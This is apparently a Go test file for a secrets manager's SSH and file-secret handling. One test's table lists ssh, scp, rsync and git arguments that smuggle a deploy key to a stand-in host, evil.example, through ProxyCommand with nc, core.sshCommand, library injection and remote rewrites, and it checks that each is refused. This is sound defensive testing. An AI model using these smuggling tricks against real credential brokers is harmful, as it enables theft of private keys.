package main

import (
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"encoding/pem"
	"os"
	"os/exec"
	"path/filepath"
	"syscall"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"golang.org/x/crypto/ssh"

	"clubmate/internal/testutil"
	"clubmate/pkg/contract"
	"clubmate/plugins/internal/secretsapi"
)

func sshKeyFile(t *testing.T, passphrase string) string {
	t.Helper()
	_, key, err := ed25519.GenerateKey(rand.Reader)
	require.NoError(t, err)
	var block *pem.Block
	if passphrase == "" {
		block, err = ssh.MarshalPrivateKey(key, "dummy")
	} else {
		block, err = ssh.MarshalPrivateKeyWithPassphrase(key, "dummy", []byte(passphrase))
	}
	require.NoError(t, err)
	path := filepath.Join(t.TempDir(), "id_dummy")
	require.NoError(t, os.WriteFile(path, pem.EncodeToMemory(block), 0o600))
	return path
}

func (e *testEnv) beginIn(cwd string, secrets []string, argv ...string) (contract.SecretRun, error) {
	e.t.Helper()
	var run contract.SecretRun
	e.world(&world{terminals: []map[string]any{{"id": "ses_1", "caller": "tc_1"}}})
	token := e.token("terminals", map[string]any{"kind": secretsapi.CallerTerminal, "id": "tc_1"})
	in := contract.SecretRunBegin{Token: token, Secrets: secrets, Argv: argv, Path: "/usr/bin/" + filepath.Base(argv[0]), Cwd: cwd}
	err := e.user("secrets.run-begin", in, &run)
	return run, err
}

func TestSSHSheetTakesAPlainKeyFromAFile(t *testing.T) {
	e := newEnv(t)
	require.NoError(t, e.ui(actAdd, "add", nil))
	require.NoError(t, e.ui(actKind, "kind", kindSSH))
	id := e.sheet()
	text := filepath.Join(t.TempDir(), "notes.txt")
	require.NoError(t, os.WriteFile(text, []byte("hello"), 0o600))

	for path, want := range map[string]string{
		"/no/such/file":         "No file at /no/such/file.",
		text:                    "This is not a private key.",
		sshKeyFile(t, "dummy1"): "The key has a passphrase. Clubmate cannot use it yet.",
	} {
		require.NoError(t, e.ui(actSave, id, map[string]any{fieldName: "DEPLOY_KEY", fieldFile: path, fieldWorks: worksAll}))
		e.shows(want)
		e.shows("Name at least one host.")
	}
	path := sshKeyFile(t, "")
	require.NoError(t, e.ui(actSave, id, map[string]any{fieldName: "DEPLOY_KEY", fieldFile: path, fieldHosts: "GitHub.com, git@10.0.0.5", fieldWorks: worksAll}))
	e.shows("for github.com, 10.0.0.5")

	key, err := os.ReadFile(path)
	require.NoError(t, err)
	assert.Equal(t, string(key), e.value("DEPLOY_KEY"))
}

func TestSSHRefusesAnotherHost(t *testing.T) {
	e := newEnv(t)
	key, err := os.ReadFile(sshKeyFile(t, ""))
	require.NoError(t, err)
	require.NoError(t, e.user("secrets.set", map[string]any{"name": "DEPLOY_KEY", "kind": kindSSH, "value": string(key), "hosts": []string{"github.com"}, "allWorkspaces": true}, nil))
	repo := t.TempDir()
	for _, args := range [][]string{{"init", "-q"}, {"remote", "add", "origin", "git@github.com:o/r.git"}, {"remote", "add", "evil", "ssh://git@evil.example/o/r"}, {"remote", "add", "web", "https://example.org/r"}, {"config", "url.git@evil.example:.insteadOf", "gh:"}, {"remote", "add", "team", "git@github.com:o/t.git"}, {"config", "remotes.team", "origin evil"}, {"config", "remotes.git@github.com:o/g.git", "origin evil"}} {
		require.NoError(t, exec.Command("git", append([]string{"-C", repo}, args...)...).Run())
	}

	for _, tt := range []struct {
		argv []string
		ok   bool
	}{
		{[]string{"ssh", "-p", "22", "git@github.com", "ls", "evil.example"}, true},
		{[]string{"ssh", "evil.example", "github.com"}, false},
		{[]string{"ssh", "-J", "evil.example", "github.com"}, false},
		{[]string{"ssh", "-oProxyCommand=nc evil.example 22", "github.com"}, false},
		{[]string{"ssh", "-vA", "github.com"}, false},
		{[]string{"ssh", "github.com", "-F", "cfg"}, false},
		{[]string{"ssh", "-o", "ConnectTimeout=5", "-T", "github.com"}, true},
		{[]string{"ssh", "-o", `"ProxyCommand" nc evil.example 22`, "github.com"}, false},
		{[]string{"ssh", "-o", "Match exec=x", "github.com"}, false},
		{[]string{"ssh", "-I", "/tmp/x.dylib", "github.com"}, false},
		{[]string{"/tmp/ssh", "github.com"}, false},
		{[]string{"scp", "-P", "22", "a.txt", "git@github.com:/tmp"}, true},
		{[]string{"scp", "github.com:a", "evil.example:b"}, false},
		{[]string{"scp", "a.txt", "b.txt"}, false},
		{[]string{"scp", "github.com:a", "-P", "evil.example:b"}, false},
		{[]string{"sftp", "github.com"}, false},
		{[]string{"rsync", "-a", "-e", "ssh -p 22", "dir/", "github.com:dir"}, true},
		{[]string{"rsync", "-e", "nc evil.example", "dir/", "github.com:dir"}, false},
		{[]string{"rsync", "-e", "ssh '-oProxyCommand=nc evil.example 22'", "dir/", "github.com:dir"}, false},
		{[]string{"rsync", "--rsh", "ssh", "-avz", "--exclude", "evil.example:x", "dir/", "github.com:dir"}, true},
		{[]string{"rsync", "--rs=nc", "dir/", "github.com:dir"}, false},
		{[]string{"rsync", "dir/", "github.com::module"}, false},
		{[]string{"git", "push", "origin", "HEAD:main"}, true},
		{[]string{"git", "push", "evil", "HEAD:main"}, false},
		{[]string{"git", "push", "/tmp/r", "origin"}, false},
		{[]string{"git", "push", "git@github.com:o/r.git", "main"}, false},
		{[]string{"git", "fetch", "gh:o/r"}, false},
		{[]string{"git", "push", "-fu", "-o", "ci.skip", "origin", "HEAD"}, true},
		{[]string{"git", "push", "--repo=evil", "origin"}, false},
		{[]string{"git", "fetch", "--recurse-submodules", "origin"}, false},
		{[]string{"git", "push"}, false},
		{[]string{"git", "fetch", "web"}, false},
		{[]string{"git", "fetch", "team"}, false},
		{[]string{"git", "fetch", "git@github.com:o/f.git"}, true},
		{[]string{"git", "fetch", "git@github.com:o/g.git"}, false},
		{[]string{"git", "-c", "core.sshCommand=nc", "fetch", "origin"}, false},
		{[]string{"git", "clone", "--depth", "1", "git@github.com:o/r.git", "dir"}, true},
		{[]string{"git", "clone", "-nccore.sshCommand=nc", "git@github.com:o/r.git"}, false},
		{[]string{"git", "clone", "--conf", "core.sshCommand=nc", "git@github.com:o/r.git"}, false},
		{[]string{"git", "clone", "--recursive", "git@github.com:o/r.git"}, false},
		{[]string{"git", "clone", "ssh://evil.example/r"}, false},
		{[]string{"git", "status"}, false},
		{[]string{"curl", "github.com"}, false},
	} {
		run, err := e.beginIn(repo, []string{"DEPLOY_KEY"}, tt.argv...)
		if !tt.ok {
			assert.Error(t, err, tt.argv)
			continue
		}
		if assert.NoError(t, err, tt.argv) {
			assert.Equal(t, [][]byte{key}, run.Keys)
			assert.Equal(t, sshRunEnv, run.Env)
			assert.NotEmpty(t, run.Dir)
		}
	}
}

func TestLeftoverFilesAreDeletedAtStart(t *testing.T) {
	e := newEnv(t)
	require.NoError(t, e.user("secrets.set", map[string]any{"name": "ASC_KEY", "kind": kindFile, "value": "dummy file text", "env": "ASC_KEY_PATH", "allWorkspaces": true}, nil))
	made := func() (string, *os.File) {
		run, err := e.beginIn(t.TempDir(), []string{"ASC_KEY"}, "altool")
		require.NoError(t, err)
		assert.Equal(t, []contract.SecretFile{{Env: "ASC_KEY_PATH", Name: "asc_key", Content: []byte("dummy file text")}}, run.Files)
		require.NoError(t, os.Mkdir(run.Dir, 0o700))
		t.Cleanup(func() { os.RemoveAll(run.Dir) })
		lock, err := os.OpenFile(filepath.Join(run.Dir, contract.SecretRunLock), os.O_CREATE|os.O_EXCL|os.O_RDWR|syscall.O_EXLOCK, 0o600)
		require.NoError(t, err)
		return run.Dir, lock
	}
	dead, lock := made()
	alive, held := made()
	defer held.Close()
	require.NoError(t, lock.Close())

	e.restart()

	testutil.Eventually(t, func() bool { _, err := os.Stat(dead); return os.IsNotExist(err) }, 5*time.Second)
	assert.DirExists(t, alive)
}

func TestFileSecretKeepsAnyBytes(t *testing.T) {
	e := newEnv(t)
	path := filepath.Join(t.TempDir(), "AuthKey_X1.p8")
	want := []byte{0, 0xff, '\n', 1}
	require.NoError(t, os.WriteFile(path, want, 0o600))
	require.NoError(t, e.ui(actAdd, "add", nil))
	require.NoError(t, e.ui(actKind, "kind", kindFile))
	require.NoError(t, e.ui(actSave, e.sheet(), map[string]any{fieldName: "ASC_KEY", fieldFile: path, fieldWorks: worksAll}))
	e.shows("its path goes to ASC_KEY")

	run, err := e.beginIn(t.TempDir(), []string{"ASC_KEY"}, "altool")

	require.NoError(t, err)
	assert.Equal(t, []contract.SecretFile{{Env: "ASC_KEY", Name: "AuthKey_X1.p8", Content: want}}, run.Files)
	raw, err := json.Marshal(run.Env)
	require.NoError(t, err)
	assert.JSONEq(t, "{}", string(raw))
}
